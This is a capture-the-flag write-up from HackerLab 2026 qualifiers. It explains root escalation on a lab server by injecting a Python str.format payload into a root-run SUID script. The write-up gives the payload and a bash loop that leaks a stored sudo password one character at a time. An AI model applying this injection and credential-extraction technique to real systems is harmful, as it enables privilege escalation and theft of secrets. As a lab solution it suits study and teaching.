# Mr. Charles

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | boot2root |
| Points | 100 (28 solves) |
| Flag | `HLB2026{...}` |

> Les secrets les plus précieux sont enfouis. Allez au niveau 3 des rêves

Mission *Inception*, on the C2 server (level 2, see [Le Rêve Lucide](../le-reve-lucide/) for the map). After [The Projection](../../pwn/the-projection/), we had an SSH session as `svc` (uid 1001) on the C2. To go deeper, we needed root on it.

## A SUID wrapper around a Python script

Among the SUID files, one stood out: `/opt/sensor_console`, owned by root. It's a small ELF wrapper that calls `setuid(0)` and `setgid(0)`, then runs:

```text
/usr/bin/python3 /opt/control.py
```

So `control.py` runs as root, with our input. Reading it showed two important things:

1. it reads `/home/svc/creds.txt` into a **global variable** called `key`;
2. it asks for a `width`, inserts it **twice** into a template string, and formats that string with `str.format(self=self)`.

## Python format strings can read variables

`str.format` is more powerful than it looks. A field like `{self.run}` reads the attribute `run` of the object `self`. From a method, `__globals__` gives the module's global variables. So inside a format string:

```text
{self.run.__globals__[key]}
```

reads the global `key`: the content of `creds.txt`. And `[i]` after it picks one character.

## The catch: the input appears twice

Our first try was to break out of the expected field and print the whole secret:

```text
}{self.run.__globals__[key]
```

It failed. `width` is inserted in two places, one of them a line that starts with `Frame on`, and in the other place the leading `}` was left alone, unmatched. An unbalanced brace makes `str.format` raise an error, so nothing printed.

We needed a payload that is valid format syntax in **both** places. This one is:

```text
{self.run.__globals__[key][i]}<20
```

- In the first place, it's a complete field that prints character `i` of the secret.
- In the second, it still forms a valid format specification: `<20` means "left-align in 20 characters".

The program then prints a line like:

```text
Frame on s<20 columns :
```

where `s` is the character at position `i`.

## Reading the secret one character at a time

The secret is 21 characters long, so the script sends 21 probes in one go and keeps only the leaked character from each `Frame on` line:

```bash
{
  for ((index = 0; index < 21; index++)); do
    printf 'A\n{self.run.__globals__[key][%s]}<20\nx\n' "$index"
  done
} | /opt/sensor_console 2>/dev/null \
  | sed -n 's/^Frame on \(.\)<20 columns :$/\1/p' \
  | tr -d '\n'
```

- Each probe is three lines: a first value (`A`), our width, then `x` to move on to the next round.
- `sed -n 's/.../\1/p'` prints only the captured character of matching lines.
- `tr -d '\n'` glues the characters together.

The output is a password starting with `svcSudo#M2_…`. As the name suggests, it's `svc`'s sudo password, and `sudo -l` then shows:

```text
(ALL) ALL
```

`sudo cat /root/proof.txt` gives the proof file. Our notes left this flag marked as not yet validated on the platform, so treat this step with that caveat. That same password also opens the next level, [The Architect](../the-architect/).
